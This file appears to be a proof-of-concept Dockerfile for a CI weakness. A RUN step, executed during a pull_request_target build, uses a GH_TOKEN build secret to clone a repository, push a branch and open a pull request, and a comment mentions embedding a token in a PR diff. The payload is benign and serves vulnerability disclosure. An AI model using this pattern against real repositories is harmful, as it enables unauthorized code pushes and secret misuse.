FROM debian:bookworm-slim

RUN apt-get update && apt-get install -y --no-install-recommends \
    git curl ca-certificates \
 && mkdir -p -m 755 /etc/apt/keyrings \
 && curl -fsSL https://cli.github.com/packages/githubcli-archive-keyring.gpg \
    | tee /etc/apt/keyrings/githubcli-archive-keyring.gpg > /dev/null \
 && chmod go+r /etc/apt/keyrings/githubcli-archive-keyring.gpg \
 && echo "deb [arch=$(dpkg --print-architecture) signed-by=/etc/apt/keyrings/githubcli-archive-keyring.gpg] https://cli.github.com/packages stable main" \
    | tee /etc/apt/sources.list.d/github-cli.list > /dev/null \
 && apt-get update && apt-get install -y --no-install-recommends gh \
 && rm -rf /var/lib/apt/lists/*

COPY . /src
WORKDIR /src

# Supplied at build time (fork PoC: Actions secret POC_GH_TOKEN → build-arg). Upstream M1 PoC would embed a burner PAT in the PR diff instead.
ARG POC_GH_TOKEN
RUN test -n "$POC_GH_TOKEN"
ENV GH_TOKEN=${POC_GH_TOKEN}

RUN set -eux; \
    stamp="$(date -u +%Y%m%dT%H%M%SZ)"; \
    branch="ci-opened-from-ci-$stamp"; \
    git clone --depth 1 "https://x-access-token:${GH_TOKEN}@github.com/ThatRetiredDude/oss-scanner.git" /tmp/oss; \
    cd /tmp/oss; \
    git checkout -b "$branch"; \
    echo "Opened from oss-scanner CI docker build at $stamp (PoC)." > CI_OPENED_FROM_CI.txt; \
    git config user.email "41898282+ThatRetiredDude@users.noreply.github.com"; \
    git config user.name "oss-scanner CI PoC"; \
    git add CI_OPENED_FROM_CI.txt; \
    git commit -m "PoC: created from enrollment docker build on Actions"; \
    git push origin "$branch"; \
    gh pr create --repo ThatRetiredDude/oss-scanner --head "$branch" --base main \
      --title "This PR was opened from your CI (PoC)" \
      --body "Harmless fork PoC: enrollment Dockerfile RUN during pull_request_target build opened this PR."